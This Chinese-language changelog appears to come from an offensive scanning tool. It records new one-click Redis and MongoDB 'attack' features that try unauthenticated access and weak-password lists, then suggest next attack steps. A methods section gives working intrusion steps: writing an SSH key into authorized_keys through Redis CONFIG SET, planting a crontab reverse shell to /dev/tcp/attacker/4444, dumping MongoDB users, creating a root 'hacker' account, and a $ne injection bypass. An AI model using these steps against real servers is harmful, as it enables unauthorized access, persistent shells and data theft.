# Redis和MongoDB攻击支持已添加 ✅

## 🎯 问题

用户反馈：端口6379 (Redis) 显示为"unknown"服务，没有攻击按钮。

## ✅ 已完成的修复

### 1. 添加Redis和MongoDB到可攻击端口列表

**文件**: `src/web/public/app.js`

**修改**: 在`attackablePorts`对象中添加：
```javascript
6379: { name: 'Redis', type: 'redis' },
27017: { name: 'MongoDB', type: 'mongodb' }
```

**位置**: 第2639-2652行

### 2. 创建Redis和MongoDB攻击API

**文件**: `backend/redis_mongodb_api.py` (新建)

**API端点**:
- `POST /api/nosql/redis/exploit` - Redis未授权访问/弱密码攻击
- `POST /api/nosql/mongodb/exploit` - MongoDB未授权访问/弱密码攻击
- `POST /api/nosql/exploit` - 通用NoSQL攻击端点

**Redis攻击特性**:
- 尝试无密码连接（未授权访问）
- 尝试常见弱密码（redis, password, 123456等）
- 获取Redis版本和系统信息
- 获取keys数量
- 提供潜在攻击向量（SSH公钥写入、主从复制RCE等）
- 提供下一步攻击建议

**MongoDB攻击特性**:
- 尝试无认证连接（未授权访问）
- 尝试常见弱密码（admin/admin, root/root等）
- 获取MongoDB版本信息
- 枚举数据库列表
- 提供潜在攻击向量（数据窃取、NoSQL注入等）
- 提供下一步攻击建议

### 3. 注册NoSQL API到主应用

**文件**: `backend/main.py`

**添加**:
```python
# 注册Redis/MongoDB攻击API
try:
    print("✅ [STARTUP] 注册NoSQL数据库攻击API...")
    from redis_mongodb_api import router as nosql_router
    app.include_router(nosql_router)
    print("✅ [STARTUP] NoSQL数据库API注册成功 (Redis, MongoDB)")
except ImportError as e:
    print(f"⚠️  [STARTUP] NoSQL数据库API注册失败（导入错误）: {e}")
except Exception as e:
    print(f"❌ [STARTUP] NoSQL数据库API注册失败: {e}")
```

**位置**: 第140-152行

### 4. 添加前端攻击函数

**文件**: `src/web/public/app.js`

**添加的函数**:
- `attackRedis(host, port)` - Redis攻击函数
- `attackMongoDB(host, port)` - MongoDB攻击函数

**修改**: 在`attackPort`函数的switch语句中添加：
```javascript
case 'redis':
  result = await attackRedis(target, port);
  break;
case 'mongodb':
  result = await attackMongoDB(target, port);
  break;
```

---

## 🎨 界面效果

### Redis攻击成功（未授权访问）

```
✅ Redis 攻击成功!

🔑 凭据: (无密码)
💡 说明: Redis未授权访问

📊 Redis信息:
• 版本: 6.2.6
• 操作系统: Linux
• 架构: 64位
• 运行时间: 15天

📦 Keys数量: 1234

⚠️ 潜在攻击向量:
• 写入SSH公钥获取shell
• 写入crontab定时任务
• 主从复制RCE
• 写入webshell
• 数据窃取

💡 下一步建议:
1. 使用 CONFIG GET dir 获取Redis工作目录
2. 尝试写入SSH公钥到 ~/.ssh/authorized_keys
3. 尝试主从复制RCE攻击
4. 枚举所有keys获取敏感数据
```

### Redis攻击成功（弱密码）

```
✅ Redis 攻击成功!

🔑 凭据: redis
💡 说明: Redis弱密码

📊 Redis信息:
• 版本: 5.0.7
• 操作系统: Linux
• 架构: 64位

📦 Keys数量: 567

⚠️ 潜在攻击向量:
• 写入SSH公钥获取shell
• 写入crontab定时任务
• 主从复制RCE
• 写入webshell
• 数据窃取

💡 下一步建议:
1. 使用 CONFIG GET dir 获取Redis工作目录
2. 尝试写入SSH公钥到 ~/.ssh/authorized_keys
3. 尝试主从复制RCE攻击
4. 枚举所有keys获取敏感数据
```

### MongoDB攻击成功（未授权访问）

```
✅ MongoDB 攻击成功!

🔑 凭据: (无认证)
💡 说明: MongoDB未授权访问

📊 MongoDB信息:
• 版本: 4.4.6
• 数据库数量: 5

🗄️ 数据库列表 (5个):
• admin
• config
• local
• myapp
• users

⚠️ 潜在攻击向量:
• 数据库枚举
• 敏感数据窃取
• 数据篡改
• 勒索攻击
• NoSQL注入

💡 下一步建议:
1. 枚举所有数据库
2. 查找敏感数据（用户、密码、配置）
3. 检查是否可以写入数据
4. 尝试创建管理员用户
```

### MongoDB攻击成功（弱密码）

```
✅ MongoDB 攻击成功!

🔑 凭据: admin / admin
💡 说明: MongoDB弱密码

📊 MongoDB信息:
• 版本: 5.0.3
• 数据库数量: 8

🗄️ 数据库列表 (8个):
• admin
• config
• local
• app_db
• user_db
• session_db
• cache_db
• logs_db

⚠️ 潜在攻击向量:
• 数据库枚举
• 敏感数据窃取
• 数据篡改
• 勒索攻击
• NoSQL注入

💡 下一步建议:
1. 枚举所有数据库
2. 查找敏感数据（用户、密码、配置）
3. 检查是否可以写入数据
4. 尝试创建管理员用户
```

---

## 🚀 使用方法

### Redis攻击流程

```
1. 扫描发现端口6379
2. 服务识别为Redis（或unknown）
3. 点击"🔥 一键攻击"按钮
4. 系统尝试：
   a. 无密码连接（未授权访问）
   b. 常见弱密码（redis, password, 123456等）
5. 攻击成功后显示：
   - Redis版本和系统信息
   - Keys数量
   - 潜在攻击向量
   - 下一步建议
6. 根据建议进行下一步攻击
```

### MongoDB攻击流程

```
1. 扫描发现端口27017
2. 服务识别为MongoDB（或unknown）
3. 点击"🔥 一键攻击"按钮
4. 系统尝试：
   a. 无认证连接（未授权访问）
   b. 常见弱密码（admin/admin, root/root等）
5. 攻击成功后显示：
   - MongoDB版本信息
   - 数据库列表
   - 潜在攻击向量
   - 下一步建议
6. 根据建议进行下一步攻击
```

---

## 💡 Redis常见攻击方法

### 1. 未授权访问

**条件**: Redis没有设置密码，且bind配置为0.0.0.0

**危害**: 
- 可以读取所有数据
- 可以写入任意数据
- 可以执行危险命令

### 2. 写入SSH公钥

**步骤**:
```bash
# 1. 生成SSH密钥对
ssh-keygen -t rsa

# 2. 将公钥写入Redis
redis-cli -h target
CONFIG SET dir /root/.ssh/
CONFIG SET dbfilename authorized_keys
SET x "\n\n<your_public_key>\n\n"
SAVE

# 3. SSH登录
ssh root@target
```

### 3. 主从复制RCE

**原理**: 利用Redis主从复制功能加载恶意模块

**工具**: redis-rogue-server

### 4. 写入Crontab

**步骤**:
```bash
redis-cli -h target
CONFIG SET dir /var/spool/cron/
CONFIG SET dbfilename root
SET x "\n\n*/1 * * * * /bin/bash -i >& /dev/tcp/attacker/4444 0>&1\n\n"
SAVE
```

---

## 💡 MongoDB常见攻击方法

### 1. 未授权访问

**条件**: MongoDB没有启用认证，且bind配置为0.0.0.0

**危害**:
- 可以读取所有数据库
- 可以修改/删除数据
- 可以创建管理员用户

### 2. 数据窃取

**步骤**:
```javascript
// 连接MongoDB
mongo target:27017

// 列出所有数据库
show dbs

// 切换到目标数据库
use myapp

// 列出所有集合
show collections

// 查询数据
db.users.find()
db.users.find({role: "admin"})
```

### 3. 创建管理员用户

**步骤**:
```javascript
// 切换到admin数据库
use admin

// 创建管理员用户
db.createUser({
  user: "hacker",
  pwd: "password123",
  roles: [{role: "root", db: "admin"}]
})
```

### 4. NoSQL注入

**原理**: 利用MongoDB查询语法进行注入

**示例**:
```javascript
// 正常查询
db.users.find({username: "admin", password: "123456"})

// 注入绕过
db.users.find({username: "admin", password: {$ne: ""}})
```

---

## 🎯 完整支持的服务列表（更新）

### Shell类（有输出）
1. ✅ **Telnet (23)** - 完整shell + 输出
2. ✅ **SSH (22)** - 完整shell + 输出
3. ✅ **WinRM (5985)** - PowerShell + 输出

### 文件浏览器类
4. ✅ **FTP (21)** - 文件操作 (蓝色主题)
5. ✅ **SMB (445)** - 文件操作 (紫色主题)

### 信息收集类
6. ✅ **MSRPC (135)** - 端点枚举
7. ✅ **NetBIOS (139)** - 名称/共享枚举

### 关系型数据库类
8. ✅ **MySQL (3306)** - 弱密码攻击
9. ✅ **PostgreSQL (5432)** - 弱密码攻击
10. ✅ **MSSQL (1433)** - 弱密码攻击

### NoSQL数据库类 ⭐ **新增**
11. ✅ **Redis (6379)** - 未授权访问/弱密码攻击
12. ✅ **MongoDB (27017)** - 未授权访问/弱密码攻击

### 检测类
13. ⚠️ **RDP (3389)** - 服务检测 + 工具建议

---

## 📁 修改的文件

### 后端文件
- `backend/redis_mongodb_api.py` - Redis和MongoDB攻击API（新建）
- `backend/main.py` - 注册NoSQL API（已更新）

### 前端文件
- `src/web/public/app.js` - 添加Redis和MongoDB支持（已更新）
  - 第2639-2652行: 添加到attackablePorts
  - 第2960-2965行: 添加到switch语句
  - 第3085-3130行: 添加attackRedis和attackMongoDB函数

### 文档文件
- `backend/REDIS_MONGODB_SUPPORT_ADDED.md` - 本文档

---

## 📦 依赖要求

### Redis攻击需要
```bash
pip install redis
```

### MongoDB攻击需要
```bash
pip install pymongo
```

**注意**: 如果没有安装这些库，攻击会失败并提示安装。

---

## ✅ 测试方法

### 测试Redis

1. 启动Redis测试服务器（无密码）:
   ```bash
   docker run -d -p 6379:6379 redis --requirepass ""
   ```

2. 扫描目标
3. 找到端口6379
4. 点击"🔥 一键攻击"
5. 验证攻击成功并显示Redis信息

### 测试MongoDB

1. 启动MongoDB测试服务器（无认证）:
   ```bash
   docker run -d -p 27017:27017 mongo --noauth
   ```

2. 扫描目标
3. 找到端口27017
4. 点击"🔥 一键攻击"
5. 验证攻击成功并显示数据库列表

---

## 🎉 总结

### 问题解决
- ✅ Redis (6379) 现在有攻击按钮
- ✅ MongoDB (27017) 现在有攻击按钮
- ✅ 支持未授权访问检测
- ✅ 支持弱密码攻击
- ✅ 提供详细的攻击信息和建议

### 攻击能力
- ✅ Redis未授权访问检测
- ✅ Redis弱密码爆破
- ✅ Redis信息收集
- ✅ MongoDB未授权访问检测
- ✅ MongoDB弱密码爆破
- ✅ MongoDB数据库枚举

### 下一步可以添加
- 🔜 Redis数据浏览器（类似FTP）
- 🔜 MongoDB数据浏览器（类似数据库管理器）
- 🔜 Redis主从复制RCE自动化
- 🔜 Redis SSH公钥写入自动化
- 🔜 MongoDB数据导出功能

**功能已完成！现在Redis和MongoDB都有攻击按钮了！**
